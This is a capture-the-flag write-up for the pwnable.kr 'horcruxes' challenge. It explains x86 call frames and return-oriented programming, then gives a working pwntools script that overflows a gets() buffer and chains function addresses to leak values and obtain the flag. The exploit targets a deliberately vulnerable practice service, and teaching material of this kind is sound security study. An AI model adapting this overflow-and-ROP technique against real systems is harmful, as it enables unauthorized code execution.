# horcruxes
**Tier**: toddlers-bottle  
**Points:** 7pts  
**Vulnerability:** [CWE-121: Stack-based Buffer Overflow](https://cwe.mitre.org/data/definitions/121.html)  
**Concepts:** Return-oriented Programming, x86 Function Calls  
**Date:** 2027-01-01

> Voldemort concealed his splitted soul inside 7 horcruxes.  
> Find all horcruxes, and ROP it!  
> author: jiwon choi  
> [horcruxes - pwnable.kr](https://pwnable.kr/play/69)

## 1. Recon

### 1.1. Overview

The challenge begins with a hint and a prompt asking for a menu selection, 
followed by another prompt asking how much EXP we've earned.

```bash 
$ ncat pwnable.kr 10016
Voldemort concealed his splitted soul inside 7 horcruxes.
Find all horcruxes, and destroy it!

Select Menu:0
How many EXP did you earned? : 999999999999999999999999
You'd better get more experience to kill Voldemort
```

To make sense out of the program, we obtain a rough sketch of the binary's
source code in C by analyzing it through Ghidra.

```c
int a, b, c, d, e, f, g, sum;

void hint() {
    puts("Voldemort concealed his splitted soul inside 7 horcruxes.");
    puts("Find all horcruxes, and destroy it!\n");
}

void init_ABCDEFG() {
    unsigned int seed;
    int fd = open("/dev/urandom",0);
    ssize_t bytes = read(fd,&seed,4);
    if (bytes != 4) {
        puts("/dev/urandom error");
        exit(0);
    }
    close(fd);
    srand(seed);
    int x = rand();
    a = x * -0x21524111 + (0xcafebabd < (x * -0x21524111)) * 0x35014542;
    x = rand();
    b = x * -0x21524111 + (0xcafebabd < (x * -0x21524111)) * 0x35014542;
    x = rand();
    c = x * -0x21524111 + (0xcafebabd < (x * -0x21524111)) * 0x35014542;
    x = rand();
    d = x * -0x21524111 + (0xcafebabd < (x * -0x21524111)) * 0x35014542;
    x = rand();
    e = x * -0x21524111 + (0xcafebabd < (x * -0x21524111)) * 0x35014542;
    x = rand();
    f = x * -0x21524111 + (0xcafebabd < (x * -0x21524111)) * 0x35014542;
    x = rand();
    g = x * -0x21524111 + (0xcafebabd < (x * -0x21524111)) * 0x35014542;
    sum = g + a + b + c + d + e + f;
    return;
}

void A() {
  printf("You found \"Tom Riddle\'s Diary\" (EXP +%d)\n", a);
  return;
}

void B() {
  printf("You found \"Marvolo Gaunt\'s Ring\" (EXP +%d)\n", b);
  return;
}

void C() {
  printf("You found \"Helga Hufflepuff\'s Cup\" (EXP +%d)\n", c);
  return;
}

void D() {
  printf("You found \"Salazar Slytherin\'s Locket\" (EXP +%d)\n", d);
  return;
}

void E() {
  printf("You found \"Rowena Ravenclaw\'s Diadem\" (EXP +%d)\n", e);
  return;
}

void F() {
  printf("You found \"Nagini the Snake\" (EXP +%d)\n", f);
  return;
}

void G() {
  printf("You found \"Harry Potter\" (EXP +%d)\n", g);
  return;
}

int ropme(void) {
    printf("Select Menu:");

    int menu_input;
    scanf("%d", &menu_input);
    getchar();

    if (menu_input == a) {
        A();
    } else if (menu_input == b) {
        B();
    } else if (menu_input == c) {
        C();
    } else if (menu_input == d) {
        D();
    } else if (menu_input == e) {
        E();
    } else if (menu_input == f) {
        F();
    } else if (menu_input == g) {
        G();
    } else {
        printf("How many EXP did you earned? : ");
        char exp_buf[100];
        gets(exp_buf);
        int exp = atoi(exp_buf);
        if (exp == sum) {
            int fd = open("/home/horcruxes_pwn/flag", 0);
            ssize_t bytes = read(fd, exp_buf, 100);
            exp_buf[bytes] = '\0';
            puts(exp_buf);
            close(fd);
            exit(0);
        }
        puts("You'd better get more experience to kill Voldemort");
    }
    return 0;
}

void main() {
  // ...
  hint();
  init_ABCDEFG();
  // ...
  ropme();
}
```

The snippet above roughly outlines the binary's source code. From this, we note
that our win condition is to enter the sum of variables `a`, `b`, `c`, `d`, `e`,
`f`, and `g`, where the mentioned variables and the conditions to access their 
values are influenced by `/dev/urandom`. Because `/dev/urandom` is backed by a 
CSPRNG[^man-random], we cannot reliably predict the random number, hence we 
won't be relying on satisfying the conditions, but rather on hijacking 
execution flow. 

Luckily, the function `ropme` hints that we should perform return-oriented
programming (ROP) on its function body. ROP is an exploit technique that 
utilizes the mechanics of the `ret` operation, which lets the attacker direct
control flow through existing code[^eset-rop].

### 1.2. Function Calls in Assembly

To understand how ROP works, we must first discuss how assembly handles function
calls.

There are three important registers at play in ROP:

1. `eip`/`rip`: Instruction pointer; holds the address of the instruction being 
    executed[^cs161-registers].  
2. `ebp`/`rbp`: Base pointer; holds the address of the bottom of the stack frame,
    essentially acting as an anchor[^cs161-registers].  
3. `esp`/`rsp`: Stack pointer; holds the address of the top of the stack 
    frame, essentially a dynamic companion of the static 
    `ebp`/`rbp`[^cs161-registers].  

Note that these descriptions refer to a stack as in the conceptual data 
structure, not taking the memory layout into account.

When observing a function's assembly code, we often see that the first and last 
sets of instructions are almost always identical across every function. These
are known as the prologue and the epilogue[^cs161-fncalls]:

```asm 
main:
    ...
    # pass arguments (if any)
    push    $0x2        # pass arg2
    push    $0x1        # pass arg1

    call    my_fn       # invoke fn
    # the call function does something like this underneath:
    # push    %eip      # push current instruction address to the stack; 
                        # acts as the return address for the function invoked
    # jmp     my_fn     # jump to the address of my_fn

    # clear arguments (if any)
    add     $0x8, %esp  # move 8 bytes up, clearing the two integers pushed 
                        # earlier
    ...
my_fn:
    # function prologue
    push    %ebp        # save caller's (main) base pointer

    mov     %esp, %ebp  # load current stack pointer (my_fn) to base pointer; 
                        # in other words, anchor this function's stack frame at 
                        # the beginning

    sub     $0x10, %esp # move the stack pointer down to make room for local 
                        # variables, alignment paddings, etc.

    # function body
    ...                 

    # function epilogue

    # this is often represented by the leave instruction
    mov     %ebp, %esp  # anchor the stack pointer back to the base
    pop     %ebp        # restore the caller's (main) base pointer
    
    # this is often represented by the ret instruction
    pop     %eip        # restore the return address where the program will 
                        # continue execution; note that the eip can't actually
                        # be popped, this just serves as a mental note
```

The example above is written for x86 (32-bit) environments with AT&T syntax. 
From this we can see that arguments are supplied by pushing them to the stack
in reverse order. The `call` instruction then pushes the current instruction
address to the stack[^intel-v2], which the target function will later use to 
return back to. After jumping, the function saves the caller's base pointer,
anchors its frame to its current position, and allocates space for local 
variables and padding. After the body finishes execution, the stack pointer
is restored back to the beginning, the caller's base pointer is restored, and
the saved return address is retrieved, effectively jumping back to the caller's
body where it left off[^intel-v2].

Pay attention on the order in which the arguments and the return address is 
saved, and how the base pointer anchors to the stack pointer at the beginning.
This makes it so that the base pointer `ebp` acts as the anchor which will often
be used to access arguments and local variables. Placing emphasis once more on 
the order in which the values are saved and because the stack grows downward, 
the return address can be accessed at `ebp + 4`, and the arguments can be 
accessed starting from `ebp + 8` and so on. Since the stack grows downward, the
space below remains unused, which is why it is used as a scratchpad for local 
variables.

For further reading, I highly suggest [UC Berkeley's CS161, Chapter 2. x86 
Assembly and Call Stack](https://textbook.cs161.org/memory-safety/x86.html) as
the pointer chasing here can be a little difficult to follow.

### 1.3. Return-oriented Programming

Since local variables are placed in negative offsets relative to the `ebp`, and
the return address is located at `ebp + 4`, a buffer overflow may overwrite the 
saved return address of a function. This is known as return-oriented programming
(ROP). 

Generally, ROP is a technique that hijacks control flow by chaining instruction 
sequences ending with `ret`, through means like buffer overflows and 
use-after-frees[^arm-rop].

Within ROP exists a subtechnique called chaining. ROP chaining is the act of 
chaining multiple memory addresses to occupy the saved return address and higher
addresses, making each call return to the next address as each `ret` pops the 
next 4 bytes[^codearcana-rop].

Note that for this challenge in particular, an overflow-based ROP will be used, 
but ROP may also use other vulnerabilities like use-after frees.

## 2. Exploit

### 2.1. Gathering Details

Recall that we need to run functions `A` to `G` to get the values of each 
variable and enter its sum.

```c 
int ropme() {
    // ...
    char exp_buf[100];
    gets(exp_buf);
    // ...
}
```

In the `ropme` function, we are given a 100-byte buffer, whose values are 
filled through `gets`. The `gets` function is notorious for breaking security
due to its unbounded input reading[^man-gets]. As such, we simply have to view
the assembly and compute the difference between the beginning of the buffer
(`ebp - ?`) and the saved return address (`ebp + 4`).

```asm 
0804150b <ropme>:
 80415fd:	83 ec 0c             	sub    $0xc,%esp
 8041600:	8d 45 8c             	lea    -0x74(%ebp),%eax
 8041603:	50                   	push   %eax
 8041604:	e8 77 fa ff ff       	call   8041080 <gets@plt>
 8041609:	83 c4 10             	add    $0x10,%esp
```

Here, we see the call to `gets`, therefore the pushed value must be the buffer.
Since the buffer starts at `ebp - 0x74`, its difference from `ebp + 0x4` is 120
bytes. With this in mind, we now know that we should pad our input by 120 bytes
to overwrite the return address.

We can't simply set the address to where the program starts printing the flag 
because then we'd jump mid-function, which could mess up registers which `libc` 
functions expect, ultimately leading to a segmentation fault. Therefore, we 
instead direct the flow into callable functions, namely, the functions `A` to 
`G`.

```asm 
0804129d <A>:
 804129d:	55                   	push   %ebp
 804129e:	89 e5                	mov    %esp,%ebp
 ...

080412cf <B>:
 80412cf:	55                   	push   %ebp
 80412d0:	89 e5                	mov    %esp,%ebp
 ...

08041301 <C>:
 8041301:	55                   	push   %ebp
 8041302:	89 e5                	mov    %esp,%ebp
 ...

08041333 <D>:
 8041333:	55                   	push   %ebp
 8041334:	89 e5                	mov    %esp,%ebp
 ...

08041365 <E>:
 8041365:	55                   	push   %ebp
 8041366:	89 e5                	mov    %esp,%ebp
 ...

08041397 <F>:
 8041397:	55                   	push   %ebp
 8041398:	89 e5                	mov    %esp,%ebp
 ...

080413c9 <G>:
 80413c9:	55                   	push   %ebp
 80413ca:	89 e5                	mov    %esp,%ebp
 ...

0804150b <ropme>:
 804150b:	55                   	push   %ebp
 804150c:	89 e5                	mov    %esp,%ebp
 ...
```

We take note of the function addresses, which we will later input sequentially
after the 120-byte padding.

### 2.2. Writing the exploit

```python
from pwn import *
import re

io = remote("pwnable.kr", 10016)

# initial menu
io.recvuntil(b"Select Menu:")
io.send(b"0\n")

# rop
payload = b"".join([
    b"0" * 120,             # padding
	b"\x9d\x12\x04\x08",    # A
	b"\xcf\x12\x04\x08",    # B
	b"\x01\x13\x04\x08",    # C
	b"\x33\x13\x04\x08",    # D
	b"\x65\x13\x04\x08",    # E
	b"\x97\x13\x04\x08",    # F
	b"\xc9\x13\x04\x08",    # G
    b"\x0b\x15\x04\x08",    # anchor
    b"\n"
])
io.recvuntil(b"How many EXP did you earned? : ")
io.send(payload)

# compute sum
data = io.recvuntil(b"Select Menu:").decode('utf-8')
exps = re.findall(r"-?\d+", data)
total = sum([int(i) for i in exps])
print(data)
print("sum:", total)

# send sum
io.send(b"0\n")
io.recvuntil(b"How many EXP did you earned? : ")
io.send(f"{total}\n".encode('utf-8'))

print(io.recvall().decode('utf-8'))
```

The script above makes use of all the useful details we gathered. Key detail
here is that we sent a payload starting with the 120-byte padding, followed by
the memory addresses to each function, ending with the anchor address back to 
`ropme` so we can input our final answer. After all EXP values are printed,
we extract the numeric values using a regular expression, compute its sum, and
send it back to the server.

Thus, we capture the flag like so:

```bash 
$ python exploit.py
[+] Opening connection to pwnable.kr on port 10016: Done
You'd better get more experience to kill Voldemort
You found "Tom Riddle's Diary" (EXP +-2023861935)
You found "Marvolo Gaunt's Ring" (EXP +475684387)
You found "Helga Hufflepuff's Cup" (EXP +1289385607)
You found "Salazar Slytherin's Locket" (EXP +-1725271268)
You found "Rowena Ravenclaw's Diadem" (EXP +230977268)
You found "Nagini the Snake" (EXP +1098966705)
You found "Harry Potter" (EXP +1149760184)
Select Menu:
sum: 495640948
[+] Receiving all data: Done (86B)
[*] Closed connection to pwnable.kr port 10016
[REDACTED]

/usr/bin/timeout: the monitored command dumped core
```

## 3. References

[^arm-rop]: [ARM - Providing protection for complex software: Return-oriented programming](https://support.arm.com/documentation/102433/0200/Return-oriented-programming)  
[^codearcana-rop]: [Code Arcana - Introduction to return oriented programming (ROP)](https://codearcana.com/posts/2013/05/28/introduction-to-return-oriented-programming-rop.html)  
[^cs161-registers]: [UC Berkeley CS161 - Memory Safety: x86 Assembly and Call Stack, 2.5. Registers](https://textbook.cs161.org/memory-safety/x86.html#25-registers)  
[^cs161-fncalls]: [UC Berkeley CS161 - Memory Safety: x86 Assembly and Call Stack, 2.9. x86 Function Calls](https://textbook.cs161.org/memory-safety/x86.html#28-x86-function-calls)  
[^intel-v2]: [Intel® 64 and IA-32 Architectures Software Developer’s Manual - Volume 2 (2A, 2B, 2C, & 2D): Instruction Set Reference, A-Z](https://cdrdv2.intel.com/v1/dl/getContent/671110)  
[^man-gets]: [Linux man page - gets(3)](https://man7.org/linux/man-pages/man3/gets.3.html)  
[^man-random]: [Linux man page - random(7)](https://man7.org/linux/man-pages/man7/random.7.html)  
[^eset-rop]: [ESET Glossary - Detections: Return-oriented Programming](https://help.eset.com/glossary/en-US/rop_attack.html)  
